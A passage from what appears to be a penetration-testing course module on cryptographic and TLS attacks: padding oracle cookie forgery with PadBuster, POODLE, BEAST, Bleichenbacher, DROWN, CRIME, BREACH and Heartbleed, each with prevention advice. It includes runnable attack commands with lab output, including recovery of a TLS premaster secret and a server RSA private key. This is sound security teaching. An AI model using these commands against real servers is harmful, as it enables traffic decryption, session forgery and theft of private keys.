PadBuster looks for differences in the response to determine whether the padding was valid and asks us to confirm the choice. In this case, we can use the suggested value of 2. PadBuster is also able to look at the content of the response when the `-usebody` flag is specified. By default, it only looks at the response status code and length.
After doing so, PadBuster successfully executes a padding oracle attack and decrypts the cookie value: `user=htb-stdnt`.

We could also tell PadBuster to look for a specific error string to determine whether the padding was valid. To do so, we can use the `-error` flag and provide the error string. In our web application, that would be `-error 'Invalid Padding'`.

#### Encrypting Custom Value

By decrypting the cookie, we can deduce that it stores the logged-in user's username. To access the admin panel, we can attempt to encrypt our own forged cookie for another user, for instance, the `admin` user. To do so, we can use PadBuster's `-plaintext` flag and specify the plaintext we want to encrypt:

```shell
padbuster http://<IP>:<PORT>/admin "AAAAAAAAAAAAAAAAAAAAAJQB/nhNEuPuNC8ox7cN1z0=" 16 -encoding 0 -cookies "user=AAAAAAAAAAAAAAAAAAAAAJQB/nhNEuPuNC8ox7cN1z0=" -plaintext "user=admin" 

<SNIP>

The following response signatures were returned:

-------------------------------------------------------
ID# Freq    Status  Length  Location
-------------------------------------------------------
1   1   401 12  N/A
2 **    255 500 15  N/A
-------------------------------------------------------

Enter an ID that matches the error condition
NOTE: The ID# marked with ** is recommended : 2

Continuing test with selection 2

[+] Success: (97/256) [Byte 16]
[+] Success: (9/256) [Byte 15]
[+] Success: (179/256) [Byte 14]
[+] Success: (174/256) [Byte 13]
[+] Success: (215/256) [Byte 12]
[+] Success: (235/256) [Byte 11]
[+] Success: (61/256) [Byte 10]
[+] Success: (249/256) [Byte 9]
[+] Success: (221/256) [Byte 8]
[+] Success: (192/256) [Byte 7]
[+] Success: (197/256) [Byte 6]
[+] Success: (207/256) [Byte 5]
[+] Success: (96/256) [Byte 4]
[+] Success: (233/256) [Byte 3]
[+] Success: (85/256) [Byte 2]
[+] Success: (192/256) [Byte 1]

Block 1 Results:
[+] New Cipher Text (HEX): 25d77cdf00512e4766aa152a5048f398
[+] Intermediate Bytes (HEX): 50a419ad3d304a2a0fc4132c564ef59e

-------------------------------------------------------
** Finished ***

[+] Encrypted value is: Jdd83wBRLkdmqhUqUEjzmAAAAAAAAAAAAAAAAAAAAAA%3D
-------------------------------------------------------
```

Setting the encrypted value as the user cookie allows us to access the admin panel in the web application.

Alternatively to PadBuster, there is an extension for Burp called [Padding Oracle Hunter](https://github.com/portswigger/padding-oracle-hunter) that we can use to identify and exploit padding oracle vulnerabilities. 

---

## Prevention

Generally, authenticating  the ciphertext before decrypting it by using `Authenticated Encryption with Associated Data (AEAD)` ensures a tampered ciphertext is rejected before any padding is parsed. As such, using AEAD prevents CBC record-layer padding oracle attacks entirely. AEAD modes include `AES-GCM` and `ChaCha20-Poly1305`.

Padding Oracle attacks arise from improper use of cryptographic algorithms. Even if the encryption algorithm is secure, it may still be vulnerable if misused. In particular, padding oracle attacks can be prevented by not disclosing to the user that the padding was invalid. Instead of displaying a specific error message about invalid padding, a generic error message should be displayed when the decryption fails. The application must behave the same way regardless of whether the expected padding is correct. Most importantly, remember that you should "[Never Roll-Your-Own Crypto](https://www.infosecinstitute.com/resources/cryptography/the-dangers-of-rolling-your-own-encryption/)", and instead rely on standard encryption libraries.


# POODLE & BEAST

Some attacks specifically target weaknesses in the use of CBC mode in older TLS versions. These attacks include [Padding Oracle On Downgraded Legacy Encryption (POODLE)](https://www.openssl.org/~bodo/ssl-poodle.pdf) and [Browser Exploit Against SSL/TLS (BEAST)](https://bug665814.bmoattachments.org/attachment.cgi?id=540839).

---

## POODLE Attack

`POODLE` is a padding oracle attack that targets encrypted data transmitted in SSL 3.0. Successfully exploiting it enables an attacker to decrypt network traffic and compromise confidential data, such as credentials. However, to do so, an attacker must intercept ciphertexts and be able to communicate with the target server.

The padding scheme used in SSL 3.0 is as follows:
- the last byte is the length of the padding (excluding the length itself)
- all padding bytes can have an arbitrary value

As an example, let's assume we are using an 8-byte block length and our plaintext is the 4 bytes `DE AD BE EF`. That means we require 4 bytes of padding. The last byte is the length of the padding, excluding the length itself, so it must be `03`. The remaining padding bytes can be arbitrary, so the byte stream `DE AD BE EF 00 00 00 03` is correctly padded.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> The length has to be at least <code>00</code>, so if the plaintext size is already a multiple of the block length, we have to append a full block of padding. </p>
    </div>
</div>


The POODLE attack was discovered in 2014 and completely broke SSL 3.0. To exploit it, an attacker forces the victim to send a specially crafted request containing a full block of padding. This means the attacker already knows the last byte of the padding block, since it is the padding size. The attacker intercepts the ciphertext and changes the data in the last block. If this results in a different padding size, the web server interprets the data differently, leading to a MAC error, since SSL 3.0 uses a MAC to provide integrity protection. However, if the padding size remains correct and the web server computes the MAC correctly, no MAC error is thrown. Just like in a textbook padding oracle attack, this leaks an intermediary result of the `CBC` mode to the attacker, enabling him to compute a byte of the plaintext. Applying this attack recursively allows for the decryption of entire ciphertext blocks.

This vulnerability results from the fact that padding bytes can be arbitrary except for the length field, and from the web server's different behavior for an incorrect padding length. In particular, the web server throws a MAC error if the MAC is incorrect due to an incorrect padding length.

---

## BEAST Attack

The `BEAST` attack discovered in 2011 targets predictable IVs in TLS 1.0. The attacker intercepts a correctly encrypted ciphertext and then sends a crafted ciphertext to the target server, allowing the attacker to deduce information about a plaintext block. However, depending on the block size, a block might be sufficiently large to make a brute-force attack on a whole block infeasible. Thus, BEAST additionally relies on a technique that slightly changes the original plaintext by injecting additional characters, ensuring that only one byte in the resulting plaintext block remains unknown. This allows the attacker to brute-force the plaintext byte by byte.

However, practically exploiting BEAST is rather difficult. That is because BEAST needs to bypass the same-origin policy implemented by modern web browsers to work properly. It therefore requires a separate attack, a same-origin policy bypass, for practical exploitation, limiting the risk of a real-world attack.

---

## Tools & Prevention

We can use the tool [TLS-Breaker](https://github.com/tls-attacker/TLS-Breaker) to execute a POODLE attack if a target web server supports SSL 3.0. TLS-Breaker is a collection of exploits for various TLS attacks. It requires Java to run. We can install it using the following commands:

```shell
sudo apt install maven
git clone https://github.com/tls-attacker/TLS-Breaker
cd TLS-Breaker/
mvn clean install -DskipTests=true
```

<div class="card bg-light">
    <div class="card-body">
      <p class="mb-0">Note: <code>TLS-Breaker</code> requires <a href="https://github.com/tls-attacker/TLS-Breaker/wiki/1.-TLS_Breaker-Configuration#pre-requisites">JDK 11</a>. On Pwnbox, use the <code>update-alternatives --list java</code> command to obtain the path to Java version 11.</p>
    </div>
</div>

We can then run the POODLE detection tool like so:

```shell
java -jar apps/poodle-1.0.1.jar -h
```

Let's examine an example of a web server potentially vulnerable to POODLE. We can specify the IP and port using the `-connect` flag:

```shell
java -jar apps/poodle-1.0.1.jar -connect 127.0.0.1:30001

 Server started on port 8001
23:14:08 [main] INFO : ClientTcpTransportHandler - Connection established from ports 41918 -> 30001
23:14:09 [main] INFO : WorkflowExecutor - Connecting to 127.0.0.1:30001
23:14:09 [main] INFO : ClientTcpTransportHandler - Connection established from ports 41952 -> 30001
23:14:09 [main] INFO : SendAction - Sending messages (127.0.0.1:30001): CLIENT_HELLO, 
23:14:09 [main] INFO : ReceiveAction - Received Messages (127.0.0.1:30001): SERVER_HELLO, CERTIFICATE, SERVER_HELLO_DONE, 
23:14:09 [main] INFO : Attacker - Vulnerability status: VULNERABILITY_POSSIBLE
```

On the other hand, if a web server is not vulnerable, we get the following output:

```shell
java -jar apps/poodle-1.0.1.jar -connect 127.0.0.1:443

 Server started on port 8001
23:15:48 [main] INFO : ClientTcpTransportHandler - Connection established from ports 53412 -> 443
23:15:48 [main] INFO : WorkflowExecutor - Connecting to 127.0.0.1:443
23:15:48 [main] INFO : ClientTcpTransportHandler - Connection established from ports 53414 -> 443
23:15:48 [main] INFO : SendAction - Sending messages (127.0.0.1:443): CLIENT_HELLO, 
23:15:48 [main] INFO : ReceiveAction - Received Messages (127.0.0.1:443): Alert(FATAL,HANDSHAKE_FAILURE), 
23:15:48 [main] INFO : Attacker - Vulnerability status: NOT_VULNERABLE
```

For more details on how to exploit a POODLE attack, check out the wiki of the TLS-Breaker project  [here](https://github.com/tls-attacker/TLS-Breaker/wiki/Poodle-Attack).

For detecting vulnerable services, we can also use `nmap` scripts:

```shell
nmap -p 443 --script ssl-poodle,ssl-heartbleed 127.0.0.1
```

#### Prevention

POODLE and BEAST can be prevented by disabling deprecated SSL and TLS versions as both vulnerabilities were fixed in newer TLS versions. Even if a web server supports newer TLS versions, a client might be able to force the use of SSL 3.0 or TLS 1.0 by manipulating handshake messages. Therefore, deprecated and vulnerable TLS versions should be completely disabled and not supported, even for legacy reasons.

For instance, disabling all TLS versions except for `TLS 1.2` and `TLS 1.3` in the Apache2 web server can be achieved using the following directive:

```bash
SSLProtocol -all +TLSv1.2 +TLSv1.3
```


# Bleichenbacher & DROWN

In addition to the previously discussed attacks that target padding in symmetric encryption algorithms, some attacks also target the asymmetric encryption algorithm RSA.

---

## Bleichenbacher Attack

[Bleichenbacher attacks](https://archiv.infsec.ethz.ch/education/fs08/secsem/bleichenbacher98.pdf) are a type of attack targeting `PKCS#1 v1.5` padding, which is often combined with RSA encryption to ensure that the encryption is non-deterministic. This means that encrypting the same plaintext twice yields different ciphertexts, a property that can be achieved by adding random padding before encryption.

This attack works by sending numerous adapted ciphertexts to the web server. The web server decrypts these ciphertexts and verifies the PKCS#1 padding. If the web server leaks whether the padding was valid, an attacker can deduce information about the original unmodified plaintext. By repeating these steps many times, an attacker eventually obtains enough information about the plaintext to fully reconstruct it.

In the context of TLS 1.2, Bleichenbacher attacks only work when a cipher suite that uses RSA as the key exchange algorithm is chosen. Furthermore, a flaw in the web server is required that reveals whether the PKCS#1 padding was valid. This can either be a verbose error message or a timing side channel. If these conditions are met, a Bleichenbacher attack can result in the complete leakage of the session key, allowing an attacker to decrypt the entire communication.

---

## DROWN Attack

[Decrypting RSA with Obsolete and Weakened eNcryption (DROWN)](https://drownattack.com/) is a specific type of Bleichenbacher attack that exploits a vulnerability in SSL 2.0. To successfully execute this attack, an attacker needs to intercept a large number of connections. Afterward, the attacker conducts a Bleichenbacher attack against an SSL 2.0 server that uses specifically crafted handshake messages. In particular, SSL 2.0 utilizes export encryption algorithms that are intentionally weak to comply with 1990s-era US government regulations. However, since the introduction of SSL 2.0, hardware has improved significantly, making it possible to break these weak encryption algorithms even without the vast resources of government agencies. Additionally, DROWN exploits bugs in older OpenSSL implementations, enabling an attacker to break the encryption even faster.

However, DROWN targets SSL 2.0 specifically, which has been deprecated for a long time. Web servers should no longer support SSL 2.0; however, stumbling upon an improperly configured web server with SSL 2.0 enabled may still occur occasionally in a real-world engagement.

---

## Tools 

To execute a Bleichenbacher attack, we can again use the `TLS-Breaker` tool collection. We can run the Bleichenbacher detection tool like so:

```shell
java -jar apps/bleichenbacher-1.0.1.jar -h
```

The tool can extract server information from a PCAP file and test the servers for a Bleichenbacher vulnerability. We can pass the path to a pcap file with the `-pcap` flag. Alternatively, we could also specify a target server explicitly with the `-connect` flag:

```shell
java -jar apps/bleichenbacher-1.0.1.jar -pcap ./bleichenbacher.pcap

<SNIP>
Found 1 servers from the pcap file.
┌─────────────┬─────────────┬────────┬─────────────┐
│Server Number│Host Address │Hostname│Session Count│
├─────────────┼─────────────┼────────┼─────────────┤
│            1│127.0.0.1:443│-       │            2│
└─────────────┴─────────────┴────────┴─────────────┘
Do you want to check the vulnerability of the server? (y/n):
y

<SNIP>
Found a behavior difference within the responses. The server could be vulnerable.
The server responds with a different number of protocol messages.
Vulnerable:true
Server 127.0.0.1:443 is vulnerable.
```

We can execute the attack to obtain the premaster secret by passing the `-executeAttack` flag. Executing the attack can take some time:

```shell
java -jar apps/bleichenbacher-1.0.1.jar -pcap ./bleichenbacher.pcap -executeAttack

<SNIP>
09:35:56 [main] INFO : Bleichenbacher - ====> Solution found!
 
02 14 C0 45 01 95 02 4E  E2 D0 BA 68 2B D9 2B 0A
CD 4E 83 7A 8A BC 60 EE  56 A6 4D 6F 48 FE 2D 51
1C 6A A3 CF E4 14 76 3A  AB DA 7F 4A 41 FB FE 70
D1 02 C5 68 38 55 09 96  5F 43 CC B1 86 25 AD 75
EF AB 27 E7 9C BA DB 9C  DE B5 5D CF E0 92 A1 B7
31 C5 25 9C E6 42 71 E9  AE E5 34 83 C4 38 BA 71
5D D9 6E C6 E5 69 49 C8  4B 29 0D 71 EE 70 12 66
8E 6F DD 71 6E 4E E3 26  1D 1A 98 53 D4 04 6B D7
56 98 42 71 72 2F 74 94  D1 96 27 19 EB A9 A2 BD
E8 6D 1C 3E 83 A6 32 54  64 C4 7D ED B7 E3 25 F2
B5 6D 73 37 76 51 2E EC  F5 2F 9B 25 AB 2D AD 27
E3 42 FE D1 72 0E A9 F3  C8 CC 54 8D DC A4 52 03
D1 2E B7 0D 8D 5B A8 C6  54 F5 30 6F 1F 75 00 03
03 46 E1 07 5D 56 F3 82  82 AE AC F9 E9 FA 02 7F
22 BB FB E4 A8 EC CA EF  E3 9E 5B 55 D9 4F FC 38
52 D6 AE 62 54 77 53 01  B7 19 D2 D5 E0 43 A8
09:35:56 [main] INFO : Bleichenbacher - // Total # of queries so far: 20417
214c0450195024ee2d0ba682bd92b0acd4e837a8abc60ee56a64d6f48fe2d511c6aa3cfe414763aabda7f4a41fbfe70d102c568385509965f43ccb18625ad75efab27e79cbadb9cdeb55dcfe092a1b731c5259ce64271e9aee53483c438ba715dd96ec6e56949c84b290d71ee7012668e6fdd716e4ee3261d1a9853d4046bd756984271722f7494d1962719eba9a2bde86d1c3e83a6325464c47dedb7e325f2b56d733776512eecf52f9b25ab2dad27e342fed1720ea9f3c8cc548ddca45203d12eb70d8d5ba8c654f5306f1f7500030346e1075d56f38282aeacf9e9fa027f22bbfbe4a8eccaefe39e5b55d94ffc3852d6ae6254775301b719d2d5e043a8
```

The tool gives us the padded premaster secret. We have to remove the padding to obtain the unpadded premaster secret. The premaster secret is always the final 48 bytes. Its first two bytes are the TLS version the client offered, which is `0x0303` for TLS1.2 in this case. We can use this as a sanity check to confirm that the extraction of the premaster secret succeeded:

```shell
echo -n 21[...]a8 | tail -c 96

030346e1075d56f38282aeacf9e9fa027f22bbfbe4a8eccaefe39e5b55d94ffc3852d6ae6254775301b719d2d5e043a8
```

After obtaining the premaster secret, we can decrypt the entire communication in Wireshark. To do so, we have to open the pcap file in Wireshark and extract the client's random nonce. It can be found in the `ClientHello` message in the `Random` field. We can copy the value by right-clicking the field and selecting `Copy -> as a Hex Stream`:

![Handshake Protocol: Client Hello details. Version: TLS 1.2, length 508. Includes random value and session ID with lengths.](images/module-184-019.png)

Now that we know the client's random and premaster secret, we can create a key file. This file has the following format:

```shell
PMS_CLIENT_RANDOM <client_random> <premaster_secret>
```

So, our example key file looks like this:

```shell
PMS_CLIENT_RANDOM fa372f5ada56e73ac55da8ab64abe6e544942a86a399b688728480006591e31d 030346e1075d56f38282aeacf9e9fa027f22bbfbe4a8eccaefe39e5b55d94ffc3852d6ae6254775301b719d2d5e043a8
```

Without the key file, we can only see encrypted data in Wireshark:

![Network packet capture showing TLSv1.2 protocol communication between 127.0.0.1 addresses. Includes "Client Hello," "Server Hello," "Certificate," "Client Key Exchange," "Application Data," and "Encrypted Alert."](images/module-184-021.png)

We can then tell Wireshark to use this key file to decrypt the TLS traffic. This can be done via `Edit -> Preferences -> Protocols -> TLS` and specifying the path to the key file under `(Pre)-Master-Secret log filename`. After doing so, we can now see the decrypted HTTP traffic:

![Network packet capture showing TLSv1.2 and HTTP communication between 127.0.0.1 addresses. Includes "Client Hello," "Server Hello," "Certificate," "GET / HTTP/1.1," "200 OK," and "Alert" messages.](images/module-184-020.png)

---

## Prevention

DROWN can be prevented by disabling SSL 2.0. Most up-to-date operating systems today come with crypto libraries that do not support SSL 2.0 by default. Therefore, finding web servers vulnerable to DROWN in the wild is very rare. Bleichenbacher attacks can be prevented by not revealing padding information to the TLS client. Vulnerable web servers have received patches, so keeping web servers up to date is sufficient to protect against a plain Bleichenbacher attack.


# Intro to Compression

Compression can be used to reduce data size, which is particularly important during transmission, as reduced size enables communication over connections with limited strength and speeds up the process.

---

## HTTP Compression

Compression can be applied at the application layer level. In a web context, this means applying compression at the HTTP level. More specifically, HTTP responses can be compressed by the web server. This is indicated by the `Content-Encoding` HTTP header. This header can be set to `gzip`, `br`, `zstd`, `deflate`, or the historical `compress` to inform the web browser of the compression method used to compress the data. The web browser is then able to unpack the compressed data and display the web page correctly.

If compression is applied at the HTTP level, the compressed response looks similar to this:

![HTTP request and response details. Request: GET / HTTP/1.1, host 127.0.0.1, user-agent details. Response: HTTP/1.1 200 OK, server Apache/2.4.54, content type text/html, and encoded content.](images/module-184-024.png)

Since the compression is applied only to the HTTP body, all headers are transmitted uncompressed and in their original state. This holds for `HTTP/1.1`. In `HTTP/2`, headers are compressed using `HPACK`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Most proxies like Burp automatically detect compressed responses and unpack the response by default. To view the compressed response, this option must be disabled.</p>
    </div>
</div>


---

## TLS Compression

Instead of applying compression at the application layer level, it can also be applied at the TLS level. This means that not only the application-layer payload but all application-layer data is compressed. In a web context, this means that the whole response is compressed, including all HTTP headers.

Since the compression is applied at the TLS level, it is completely transparent to any web server or web proxy, such that we cannot detect it in Burp. However, whether TLS compression is used is negotiated during the TLS handshake.

We can see the compression methods supported by the client in the `ClientHello` message in the `Compression Methods` Field:

![Handshake Protocol: Client Hello details. Version: TLS 1.2, length 842. Includes random value, session ID, cipher suites, and compression method null.](images/module-184-023.png)

The compression method is then chosen by the server in the `ServerHello` message:

![Handshake Protocol: Server Hello details. Version: TLS 1.2, length 77. Includes random value, session ID, cipher suite TLS_RSA_WITH_AES_128_CBC_SHA, and compression method null.](images/module-184-022.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> TLS compression is obsolete and has been completely removed in TLS 1.3.</p>
    </div>
</div>

---

## Example: LZ77

As an example of how compression works, let's explore the LZ77 algorithm. LZ77 works by maintaining a dictionary of recently encountered character strings and replacing repeated sequences with a reference to their first occurrence. As a simplified example, consider the following sentence: `I like HackTheBox's HackTheBox Academy`, which would be compressed as `I like HackTheBox's <13,10> Academy`. We can see that the second occurrence of `HackTheBox` has been replaced with a back reference of two numbers, the back pointer and the length. To unpack the original sentence, we follow the back pointer by moving backward 13 characters and replacing the reference with the following 10 characters, resulting in the word `HackTheBox`.

It is essential to understand that LZ77 employs a sliding window that considers only a recent history of words for compression and does not operate on the text as a whole. This is important for the upcoming compression attacks.


# CRIME & BREACH

CRIME and BREACH are two attacks exploiting compression.

---

## CRIME

[Compression Ratio Info-leak Made Easy (CRIME)](https://blog.qualys.com/product-tech/2012/09/14/crime-information-leakage-attack-against-ssltls) is a compression-based attack that targets TLS compression. As such, it can target sensitive information present in the HTTP body and HTTP headers, such as session cookies. To successfully exploit CRIME, an attacker needs to be able to intercept traffic from the victim and force the victim to adjust the request parameters slightly, for instance, via malicious JavaScript code. The attacker also needs to know the name of the session cookie and the length of its value.

Let's look at an example to illustrate how the attack works. For our example, we make the following assumptions:
- Let's assume the session cookie is called `sess` and has a length of 6 characters. The victim's session cookie's value is `abcdef`
- Our target website is called `crime.local` and we are attacking the path `/crime.html`
- A sliding-window compression algorithm is used that works similarly to LZ77, as discussed in the previous section

The attacker then forces the victim to request the target website, but appends an extra HTTP parameter to the URL with the same name as the session cookie and an arbitrary value of the correct length. An exemplary request could look like this:

```http
GET /crime.html?sess=XXXXXX HTTP/1.1
Host: crime.local
Cookie: sess=abcdef
```

This request is now compressed using a sliding-window compression algorithm, meaning that the `sess=` string present in the `Cookie` Header is replaced with a back-reference to the `sess=` string appended by the attacker to the query string. The compressed data is then encrypted. Since the attacker can intercept the ciphertext, he can determine its size.

In the second step, the attacker slightly changes the query parameter to brute-force the session cookie value, character by character, from left to right. So, the subsequent request might look like this:

```http
GET /crime.html?sess=aXXXXX HTTP/1.1
Host: crime.local
Cookie: sess=abcdef
```

In this case, the compression algorithm can now replace the string `sess=a` with a back-reference, since the additional character is the same in both the cookie's value and the query string. This means the resulting compressed data is smaller, potentially resulting in a smaller ciphertext. The attacker notices the smaller ciphertext and knows that the current character is correct. He can therefore move on to guessing the next character:

```http
GET /crime.html?sess=aaXXXX HTTP/1.1
Host: crime.local
Cookie: sess=abcdef
```

The attacker can apply this technique recursively to brute-force all characters of the cookie, thereby leaking the session cookie. Depending on the session cookie's length, multiple requests are required to perform this attack.


---

## BREACH

[Browser Reconnaissance and Exfiltration via Adaptive Compression of Hypertext (BREACH)](https://breachattack.com/) is a variant of CRIME that targets HTTP-level compression. Since HTTP-level compression in `HTTP/1.1` can only compress the HTTP body, BREACH is unable to target session cookies transmitted in HTTP headers. Therefore, potential targets of BREACH are sensitive information contained in the HTTP body, such as CSRF tokens.

Conceptually, BREACH works identically to CRIME, with the slight difference that the web server's response must contain a reflected value in the body for the attack to succeed, because the attacker cannot simply adjust the query string, since it is not part of the HTTP body.

---

## Prevention

The simplest countermeasure to prevent CRIME attacks is to disable TLS-level compression. Alternatively, compression algorithms that do not fulfill the requirements needed for the successful exploitation of CRIME can be used to mitigate this attack. As of today, up-to-date web servers and libraries are not vulnerable to CRIME as patches have been applied.

Similarly, the most straightforward countermeasure to prevent BREACH attacks is to disable HTTP-level compression.


# Heartbleed Bug

The [Heartbleed Bug](https://heartbleed.com/) (`CVE-2014-0160`) is an example of an implementation flaw in a library that provides cryptographic algorithms for TLS, resulting in a high-impact vulnerability affecting a vast number of TLS servers.

---

## The Heartbleed Bug

The base functionality of TLS can be extended with a multitude of extensions. One such extension is the `Heartbeat` extension. The heartbeat extension implements a check to see whether the current TLS connection is still alive. More specifically, the client sends a `Heartbeat Request` message to the server, and the server responds. If the client receives the expected response, he knows that the server is still there and the connection is still alive.

The Heartbeat Request message consists of an arbitrary payload chosen by the client, along with the payload length. The server then copies the payload into memory and sends the response. So, in normal usage, the client might send `("HackTheBox", 10)` to the server, which then replies with `"HackTheBox"`.

However, a bug existed in certain OpenSSL versions that implement the heartbeat extension, which failed to validate the length sent by the client. That means, a malicious client could send a small payload with a large length field, and the server would read data from its memory far beyond the end of the payload sent in the heartbeat message. For instance, an attacker might send the following heartbeat message: `("HackTheBox", 1024)`. The server would then respond with 1024 bytes of data, starting at the location where `"HackTheBox"` was stored in the server's memory, which leaks the server's memory to the client. As it turns out, this memory might contain the server's private key, leading to a complete compromise.

Since the heartbeat extension was enabled by default in the vulnerable OpenSSL versions, a massive number of servers were affected by this bug, making it very serious at the time.

---

## Tools & Prevention

To exploit the Heartbleed Bug, we can again use the `TLS-Breaker` tool collection. We can run the Heartbleed detection tool like so:

```shell
java -jar apps/heartbleed-1.0.1.jar -h
```

To identify a vulnerable server, we can pass the IP address and port using the `-connect` flag. A vulnerable server looks like this:

```shell
java -jar apps/heartbleed-1.0.1.jar -connect 127.0.0.1:443

14:04:52 [main] INFO : ClientTcpTransportHandler - Connection established from ports 50290 -> 443
14:04:52 [main] INFO : WorkflowExecutor - Connecting to 127.0.0.1:443
14:04:52 [main] INFO : ClientTcpTransportHandler - Connection established from ports 50306 -> 443
14:04:52 [main] INFO : SendAction - Sending messages (client): CLIENT_HELLO, 
14:04:52 [main] INFO : ReceiveTillAction - Received Messages (client): SERVER_HELLO, CERTIFICATE, ECDHE_SERVER_KEY_EXCHANGE, SERVER_HELLO_DONE, 
14:04:52 [main] INFO : SendDynamicClientKeyExchangeAction - Sending Dynamic Key Exchange (client): ECDH_CLIENT_KEY_EXCHANGE, 
14:04:52 [main] INFO : SendAction - Sending messages (client): CHANGE_CIPHER_SPEC, FINISHED, 
14:04:52 [main] INFO : ReceiveAction - Received Messages (client): NewSessionTicket, CHANGE_CIPHER_SPEC, FINISHED, 
14:04:52 [main] INFO : SendAction - Sending messages (client): HEARTBEAT, 
14:04:54 [main] WARN : ReceiveMessageHelper - Could not receive more Records after ParserException - Parsing will fail
14:04:54 [main] WARN : ReceiveMessageHelper - Could not parse Message as a CorrectMessage
14:04:54 [main] WARN : ReceiveMessageHelper - Could not parse Message as a CorrectMessage
14:04:54 [main] INFO : ReceiveAction - Received Messages (client): UNKNOWN_MESSAGE, HEARTBEAT, HEARTBEAT, HEARTBEAT, UNKNOWN_MESSAGE, 
14:04:54 [main] INFO : HeartbleedAttacker - Vulnerable. The server responds with a heartbeat message, although the client heartbeat message contains an invalid Length value
14:04:54 [main] INFO : Attacker - Vulnerability status: VULNERABLE
```

If a server is vulnerable, we can execute the attack to potentially retrieve the server's private key with the `-executeAttack` flag. It might make sense to increase the number of heartbeat messages sent with the `-heartbeats` flag. The tool automatically parses the dumped memory to retrieve the private key. Since the attack is not deterministic, it might be necessary to execute the attack multiple times for it to be successful:

```shell
java -jar apps/heartbleed-1.0.1.jar -connect 127.0.0.1:443 -executeAttack -heartbeats 10

<SNIP>

14:08:06 [main] INFO : HeartbleedAttacker - Prime found!
14:08:06 [main] INFO : HeartbleedAttacker - prime = 138866200437480787133930049744069974606812802444803352675811948587371053684539814119118836631172956605925289638951949511953279399653995160175263273306939560185389009715525288849417218863513613355923931846220909408574261175728746905860940035239178683224848860217455818531522986412928578052409904184896622723843
14:08:06 [main] INFO : HeartbleedAttacker - Calculated values:
14:08:06 [main] INFO : HeartbleedAttacker - p = 138866200437480787133930049744069974606812802444803352675811948587371053684539814119118836631172956605925289638951949511953279399653995160175263273306939560185389009715525288849417218863513613355923931846220909408574261175728746905860940035239178683224848860217455818531522986412928578052409904184896622723843
14:08:06 [main] INFO : HeartbleedAttacker - q = 136690192507231430111637323901426576885920897832706543756714994456952627394763359080038533987434606703453856818247354652300979569056924180599674831142271765923999473224100296160536014207384344623936095054615904056843166655954703022044705375767508334013778530118819683465877541013460546656781639216627269503219
14:08:06 [main] INFO : HeartbleedAttacker - phi = 18981647670547034231720684466754883987173383918913375628854000778181419949416003148871336061999935853734569224941856002549195228999169955980218873514237122232901330355106913794387764659966538735648519040222345160150925008863130063483216154080567177470490396579356519290912902354141136933039264833216145668349545191037200066416105053242918638613319409035015161466775645389858042304432549001661599177251768344892644424435285751066701324945968406135536147739384186086324137050950266639420220546619829499917362097598993992149973145609182607074861589938804570921258237380864172364589630618273058365026729142542341344323556
14:08:06 [main] INFO : HeartbleedAttacker - d = 1961391550192174127854684761415140674140381096157611421923482815353839447906452436397099162486283558928399267456646609537561226342102612904131135258532032161392920169748142579239115953999929815490665897743041662336421626867588031034504780435991896574914337940940268072051851240402273209187816064979168080108383356481131556979566709195737446338547675938555665859789198019136040137412716814002049981359369138526526817557650718010035573378917223039654710964662857747174680807925831296552386187065466612347839787065938131358463435037694502572759856067039756996486881968097596399789446855164947300730289908804137137552209
14:08:06 [main] INFO : HeartbleedAttacker - Encoded private key: 
-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAll0Vwr1LOSaW/XoEER3qtS/6Lz/nnvUDcEbCfBOvqtZfVzwV
BtQlWg65SKkIIl3/OJHTWvBQbflmFl0PsLImEZTQ5sQDehfE1tc4ITaBp042z38h
oc0dphhniRPAXKECuel+iv4t1hIFXp8w5p8wTcNHtSehZpma3PE3ZzrwdFW0zPI5
wrYKCiOotDskKqbOGp1vPs14cSPBZAiCg9MDfPxmW1ww+uAj7BomWiI+EjEzieXk
dq2RMmjV0zAuV9Hx4nnBXSfVFPkO9lDstE+rzKoee/Y5y0WSjxJpdToktei/U5lK
KO8O/wOfPeajI+4XwGibISDZFoWxj0UDxQhz2QIDAQABAoIBAA+JhtocnU1Gg4ul
tA3gvYQDdSK0w8ZVIwnTBf20Ow64IBnvh2yxNzrbEqJDdSe39sttph1bf7QddUMS
UrC7d9uRORTfZEyVcC2TB6XG8BbNqjQ+usbxXwLuuqQbemEX8iQr0HukUDAypINm
h7MM9/zRFPPPKIpljO8Prd3o5TfgCsZZzgi+Ffp0pD3hJVjwq+xUEbf5bkaKj9WR
KKcFsWmhQWPh0wSdOxXgCXmrbCPQvY3LaU6X0w2ab2g/HubCrw7GxaR8FJLIc9HX
B/d3Qd6xgCLPq6+06LKNPtbANM99YIjszgiPLCXaeWQPdzONTqSV9STVYYXXVSES
NuShO1ECgYEAxcCFRVOmmXQxj8GXXG1tv1wD0vn7DUYAciIOtBRasiQDDLzulJBl
pc1wrYFLdAQrXFAhU5i333c7uig+OafW5GzV56qbm1FNakziOXqMZrOK6a2J+ZRq
H7NlK22F9YM8EDLIte/BSnc3S0LlSjV1zTOMtiAJft+qaM1BiJ+8gwMCgYEAwqc+
XgivntX1xpgDEoJ6C665IthI4gV0a4d+yb21Y/jasPnKCtvgkkO96PshRJB8CS49
RCCZ2Nc+wvTxYhfNeCjBeMykYR9D9yLl7+sC4RLyMI+GxQA/Yj7MMB5r7BJiSZQj
VKnJCNbIRh/eS1wUG00GeHsF38NMlH/O3GsACPMCgYEAlIqEkQrAvcv13pIAbEEW
iwNHLBbyaYoHk7PZb5NKfT1nvQ29+IJumBi1Zt8UGlV3bKQUJIM2uvkJOFA6TXyx
gmvuUVJqCEUN7adK1voitJJw6g6c8Yh2HtHWUMS4Ny8Y0uISufcaLiFWu4XITfHS
Rw1NyRBPkanYi1iCvWmfZJkCgYEAoMIY2vZXfFl+UtaGawoBG5bgZau0fZ49qPTN
PHYF0ZvbmR+iwlcXYBS8SiblMcgV+EsM5C/8fz49IivDEt1PnzYhms9/zopQylEz
D3LK/PF1va87gYWT02LDpdXqEZyZOeUzTJ+wXTFtU6TMJPbV0DpL5sLLdiLIIzhu
slFYRQsCgYAyXODgQLUM9SGqMpRozAu8G1vfTJupBwSC/oofP8fp7VPCVP7WIQaT
iLQoxXSZoJ+hXF3eBWPDWQ2BVsx57zluBN595MLOWvr5mJWsSlVjA3/wm9TvOkDa
